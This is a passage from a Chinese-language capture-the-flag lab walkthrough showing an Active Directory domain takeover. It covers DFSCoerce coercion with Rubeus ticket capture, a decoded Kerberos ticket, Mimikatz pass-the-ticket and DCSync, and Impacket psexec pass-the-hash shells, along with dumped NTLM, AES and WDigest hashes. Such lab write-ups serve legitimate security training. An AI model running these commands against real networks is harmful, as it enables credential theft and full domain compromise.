         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : win19$
         * Domain   : XIAORANG.LAB
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
```

得到了WIN19$的NTLM

```
35333a74f838ed0a6099b82ad68ff06c
```

利用工具扫描

![](./images/07.webp)

可以看到WIN19$有一个非约束委派服务

要打结合WIN19 + DC01的非约束委派（其中DC01有DC权限）

[DFSCoerce 漏洞利用工具](https://github.com/Wh04m1001/DFSCoerce)

上传一个Rubeus，用管理员身份执行命令

```
Rubeus.exe monitor /interval:1 /nowrap /targetuser:DC01$
```

然后kali上

```
proxychains python dfscoerce.py -u "WIN19$" -hashes :35333a74f838ed0a6099b82ad68ff06c -d xiaorang.lab win19 172.22.4.7
```

dawn！这里主播忘了截图了，票据确实捕获到了

```
┌──(root㉿kali)-[/home/kali/Desktop]
└─# echo 'doIFlDCCBZCgAwIBBaEDAgEWooIEnDCCBJhhggSUMIIEkKADAgEFoQ4bDFhJQU9SQU5HLkxBQqIhMB+gAwIBAqEYMBYbBmtyYnRndBsMWElBT1JBTkcuTEFCo4IEVDCCBFCgAwIBEqEDAgECooIEQgSCBD6aqQ3V7BYaoPgAtgJQOSdNUDo3bQqv6bUP6OAlw+yOXCGNZUGF3XjSYf3kXzdHIxoEK8xnxF8zsSEhuq+pwp+EV9UjawjPbCoHiaFbIuOgVAdXF3dbuV/+ZzHXEGzGtLnURGRMk3riNr3hFiwVOgmDLOuOiVEV9GYWJLifXwGKUd9lla/un9IgtnDtsA6FrIt5yEGr+EgGZTFoCstwsIMSgrItpYdd3+mMfo0vZwLtQAVlelY0q3uIFBCJ4tHOs/Z3vBz00kgYACiLqnesSp0l52w5nRHfoAYIa8n2655ym3KJIw8DyUFrE+rQ6pglyFlkpXEWcGYGaOtfXbonXd6YnHbdPkAydeLUOEP51Qv/gaZ+3ddzlJP30EkN6aIb52uVJ3foxCee6Ve6/pTugNld7+c0tzFa803IBvWDZXXT7cAExx0bZXOTwW53K8S/4AOz0dr3FNinmA2z7dAFzjJAXJLsc046equeu6kpUUrbe6INRVJj3PRC9LLi6Vp81xr10cc+x96AyZEhVB/OoxAodRlwZWrFHat+hq0ZAUKJ6GywhGg6vULE5nynsRCtKIBsIiHkxfYUVpcZJ7yfobMGlh86cgERQmz5kilg8bL9oPE0Q7QgnrvUNYetiFidiIBGdnnCDg0soyl0m6q0F/aK9FYMC8tynq7oNuJmXMOfHrTpQiJjCRSb4+5Gwc03h1ftdeFGByx/x0tEPkb08rGPDCLkDNrvZEsdpQFbyZoBee46wtzGDTYoBGlYGXmVtZqzqmG8bSdqy39d+Rbw0Q2f0PLaz0cpJ4Blt2wb+Hmanlnk/fmh+LSrxbhcGlYwWSiKIaKrk7I+yyxE+XZGeAHOahcS2un8hjUF1ZQ5yvrJQO+w+R+xSfwaoDoBLwwuuKSwbkqu/+uNRBLYPRKzaXqMUoKpUptx6vRLgl+jcIilIokUfRwnwZgDnVzU7jflNBiD1K8tS0ceMjd9oQk6izpFV/MJ0jMcmqmDtutYrM5Wo2fZt2fdnhxvPp75yEYl1I50qBAnS3HqRfYSDSV3ifv3kfQEg7hKNioAps/WhmnGJr/Qqfqd0TaAe+on/J1Z0FiBblPSc6C0lmCG4VGoEK/tscYnluYVHmIVfSyhrIqdvodL+NdKWqczMsiNRagoToZqWv1VInobk4X4N2yHro+ygAyoeV/1r0GcmJ8J3lY/53tfMM2rvcd8PZkymss7b7u6+iVUIp84Ck739O7txfxem/H0pMe431BrQoLwfkKtGwpW6KyQsCDAClZau/N1KnAZ2GkA36UHHpXMLxrTaXpMrIrgEs3Zq0RD2E+vovrjfw2iX+gBJSb/9l5NaIRRB+N7mtpFQu1bk1FfRGglJtpjSd7SYYw85q+XThp0aW4LMqrycjUeEhYDtX0KM8e4EEEpB3gOnFLzKL2cyWYm+ewJQQd0Ot6RNzMMUDmk1fejgeMwgeCgAwIBAKKB2ASB1X2B0jCBz6CBzDCByTCBxqArMCmgAwIBEqEiBCBI65xjxTwMs9Tl6la9Ug1TeRbIHoNo4ShIsofQsvrEcKEOGwxYSUFPUkFORy5MQUKiEjAQoAMCAQGhCTAHGwVEQzAxJKMHAwUAYKEAAKURGA8yMDI1MTIxNTEyMDE1MlqmERgPMjAyNTEyMTUyMjAxNTJapxEYDzIwMjUxMjIyMTIwMTUyWqgOGwxYSUFPUkFORy5MQUKpITAfoAMCAQKhGDAWGwZrcmJ0Z3QbDFhJQU9SQU5HLkxBQg==' | base64 -d > DC01.kirbi
```

将票据解密保存为DC01.kirbi，然后传到win上

利用猕猴桃去获取域内所有用户的hash或者域管理员的

```
C:\Users\sun>cd Desktop
​
C:\Users\sun\Desktop>mimikatz.exe "kerberos::purge" "kerberos::ptt DC01.kirbi" "lsadump::dcsync /domain:xiaorang.lab /user:administrator" "exit"
​
  .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/
​
mimikatz(commandline) # kerberos::purge
Ticket(s) purge for current session is OK
​
mimikatz(commandline) # kerberos::ptt DC01.kirbi
​
* File: 'DC01.kirbi': OK
​
mimikatz(commandline) # lsadump::dcsync /domain:xiaorang.lab /user:administrator
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC01.xiaorang.lab' will be the DC server
[DC] 'administrator' will be the user account
​
Object RDN           : Administrator
​
** SAM ACCOUNT **
​
SAM Username         : Administrator
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00000200 ( NORMAL_ACCOUNT )
Account expiration   : 1601/1/1 8:00:00
Password last change : 2025/12/15 20:01:47
Object Security ID   : S-1-5-21-1913786442-1328635469-1954894845-500
Object Relative ID   : 500
​
Credentials:
  Hash NTLM: 4889f6553239ace1f7c47fa2c619c252
    ntlm- 0: 4889f6553239ace1f7c47fa2c619c252
    ntlm- 1: 4889f6553239ace1f7c47fa2c619c252
    ntlm- 2: 4889f6553239ace1f7c47fa2c619c252
    ntlm- 3: 4889f6553239ace1f7c47fa2c619c252
    lm  - 0: fa5ad9a19f91d2d3ed516f3ecec5aed2
    lm  - 1: bd49de4fabfbee495728f85e036b3850
    lm  - 2: 8470836f743956e72193183ed8bd44ef
​
Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : 74056b7ae217ba47f1526b7b3bffbd20
​
* Primary:Kerberos-Newer-Keys *
    Default Salt : XIAORANG.LABAdministrator
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : 23b87fd9c4a80c58fb0d71e2a0d5fc82b7de27156d039ad791093aa88ca95eb3
      aes128_hmac       (4096) : 3a4807b53f305c84603ff072655a5c42
      des_cbc_md5       (4096) : 64feb058753bf1a2
    OldCredentials
      aes256_hmac       (4096) : 23b87fd9c4a80c58fb0d71e2a0d5fc82b7de27156d039ad791093aa88ca95eb3
      aes128_hmac       (4096) : 3a4807b53f305c84603ff072655a5c42
      des_cbc_md5       (4096) : 64feb058753bf1a2
    OlderCredentials
      aes256_hmac       (4096) : 23b87fd9c4a80c58fb0d71e2a0d5fc82b7de27156d039ad791093aa88ca95eb3
      aes128_hmac       (4096) : 3a4807b53f305c84603ff072655a5c42
      des_cbc_md5       (4096) : 64feb058753bf1a2
​
* Primary:Kerberos *
    Default Salt : XIAORANG.LABAdministrator
    Credentials
      des_cbc_md5       : 64feb058753bf1a2
    OldCredentials
      des_cbc_md5       : 64feb058753bf1a2
​
* Packages *
    NTLM-Strong-NTOWF
​
* Primary:WDigest *
    01  1fd4772b6f3fea5f0a5a234dde150efb
    02  70b5ab2d5931d45749e4f10b80a70466
    03  0d71e6115a7e5850b3e4c777aba623df
    04  1fd4772b6f3fea5f0a5a234dde150efb
    05  354a5ce3ca3629c6ca77a73b462c0a7f
    06  a692fc773761b7edf3a3cad332053a85
    07  3b3bf4f20b86e7f890d2a6f748684c86
    08  511be1f8053c22c147fe774e84f6cfa0
    09  5cd37846466bba0ab01d0a4fb8fd421a
    10  5c90774e68ba65b15563d817ea03be1d
    11  1aa618d4990ce0b031f56c35b00ef135
    12  511be1f8053c22c147fe774e84f6cfa0
    13  385ea61fafea315b384cff461b9e114c
    14  ee5a115e84919b46e718c6c4294dba78
    15  729b4c3a8edab7f12e037ec161293f44
    16  e3ff26cc0629c51fc68f18ce47173f45
    17  bd6d0bafad3f99c28a9a18d9e5351763
    18  359507105fa376c918a80f7fb982446a
    19  20ad44fe17377c5f3815358c33ca7c34
    20  330fb8b3848b024ba40a8cef987d6795
    21  ec544c990f343fe338a4667f3791e5ab
    22  d528c47b4f30acdeb5bf49f49fed7d64
    23  41bb0903f6c2129f27bfa06e6d9b186b
    24  b5c4fc8c656c14829c0da25e0852582a
    25  8bba781aff9bb5e7939f73c216d0e750
    26  d3bb8972f7c7ffbc5b22392125c4e21f
    27  dd97e0d53b5d1ae346029810cf74d0b8
    28  0c084ded5672573ee7c4127ab474f930
    29  c922d791de366eedeb97c1bd0798d6ff
​
​
mimikatz(commandline) # exit
Bye!
```

![](./images/08.webp)

然后把没有打过的机器利用hash去连上去读flag就可以了

这里最难绷的是，主播两次都连反了，去读flag3和4的时候一直都是乱码，后面才知道搞反了

[psexec.py](https://github.com/veso266/impacket/blob/master/examples/psexec.py)

```
proxychains python3  psexec.py -hashes :4889f6553239ace1f7c47fa2c619c252 xiaorang.lab/Administrator@172.22.4.19
```

```
┌──(root㉿kali)-[/home/kali/Desktop/impacket-master/examples]
└─# proxychains python3  psexec.py -hashes :4889f6553239ace1f7c47fa2c619c252 xiaorang.lab/Administrator@172.22.4.19
​
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
​
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.19:445  ...  OK
[*] Requesting shares on 172.22.4.19.....
[*] Found writable share ADMIN$
[*] Uploading file wUSBncvA.exe
[*] Opening SVCManager on 172.22.4.19.....
[*] Creating service fCVs on 172.22.4.19.....
[*] Starting service fCVs.....
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.19:445  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.19:445 [!] Press help for extra shell commands
 ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.19:445  ...  OK
[-] Decoding error detected, consider running chcp.com at the target,
map the result with https://docs.python.org/3/library/codecs.html#standard-encodings
and then execute smbexec.py again with -codec and the corresponding codec
Microsoft Windows [�汾 10.0.14393]
​
[-] Decoding error detected, consider running chcp.com at the target,
map the result with https://docs.python.org/3/library/codecs.html#standard-encodings
and then execute smbexec.py again with -codec and the corresponding codec
(c) 2016 Microsoft Corporation����������Ȩ����
​
​
C:\windows\system32> type C:\Users\Administrator\flag\flag03.txt
   . .       . .       .         . .       . .       . .       . .    .    .       . .       . .
.+'|=|`+. .+'|=|`+. .+'|      .+'|=|`+. .+'|=|`+. .+'|=|`+. .+'|=|`+.=|`+. |`+. .+'|=|`+. .+'|=|`+.
|  | `+ | |  | `+.| |  |      |  | `+.| |  | `+.| |  | |  | |.+' |  | `+.| |  | |  | |  | |  | `+ |
|  |  | | |  |=|`.  |  |      |  |=|`.  |  | .    |  |=|  |      |  |      |  | |  | |  | |  |  | |
|  |  | | |  | `.|  |  |      |  | `.|  |  | |`+. |  | |  |      |  |      |  | |  | |  | |  |  | |
|  |  | | |  |    . |  |    . |  |    . |  | `. | |  | |  |      |  |      |  | |  | |  | |  |  | |
|  | .+ | |  | .+'| |  | .+'| |  | .+'| |  | .+ | |  | |  |      |  |      |  | |  | |  | |  |  | |
`+.|=|.+' `+.|=|.+' `+.|=|.+' `+.|=|.+' `+.|=|.+' `+.| |..|      |.+'      |.+' `+.|=|.+' `+.|  |.|
​
​
​
flag03: flag{8b18223f-4e53-48b5-8aa2-a5e3f617a487}
​
​
Here is fileserver.xiaorang.lab, you might find something interesting on this host that can help you!
```

```
proxychains python psexec.py xiaorang/Administrator@172.22.4.7 -hashes :4889f6553239ace1f7c47fa2c619c252 -codec gbk
```

┌──(root㉿kali)-[/home/kali/Desktop/impacket-master/examples]
└─# proxychains python psexec.py xiaorang/Administrator@172.22.4.7 -hashes :4889f6553239ace1f7c47fa2c619c252 -codec gbk
​
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 – Copyright Fortra, LLC and its affiliated companies
​
[proxychains] Strict chain … 39.107.115.191:5555 … 172.22.4.7:445 … OK
[*] Requesting shares on 172.22.4.7…..
[*] Found writable share ADMIN$
[*] Uploading file mNxoopxI.exe
[*] Opening SVCManager on 172.22.4.7…..
[*] Creating service AaIP on 172.22.4.7…..
[*] Starting service AaIP…..
[proxychains] Strict chain … 39.107.115.191:5555 … 172.22.4.7:445 … OK
[proxychains] Strict chain … 39.107.115.191:5555 … 172.22.4.7:445 … OK
[!] Press help for extra shell commands
[proxychains] Strict chain … 39.107.115.191:5555 … 172.22.4.7:445 … OK
Microsoft Windows [版本 10.0.14393]
(c) 2016 Microsoft Corporation。保留所有权利。
​
C:\Windows\system32> type C:\Users\Administrator\flag\flag04.txt
______   _______ _       _______ _______ _______ __________________ _______ _
( __ \ ( ____ \( \     ( ____ \( ____ \( ___ )\__   __/\__   __/( ___ )( (   /|
| ( \ )| (   \/| (     | (   \/| (   \/| (   ) |   ) (     ) (   | (   ) || \ ( |
| |   ) || (__   | |     | (__   | |     | (___) |   | |     | |   | |   | ||   \ | |
| |   | || __)   | |     | __)   | | ____ | ___ |   | |     | |   | |   | || (\ \) |
| |   ) || (     | |     | (     | | \_ )| (   ) |   | |     | |   | |   | || | \   |
| (__/ )| (____/\| (____/\| (____/\| (___) || )   ( |   | |   ___) (___| (___) || ) \ |
(______/ (_______/(_______/(_______/(_______)|/     \|   )_(   \_______/(_______)|/   )_)
​
​
Awesome! Now you have taken over the entire domain network.
​
​
flag04: flag{6766124d-f1a0-4761-95a7-53d508b29c47}
​

![](./images/09.webp)
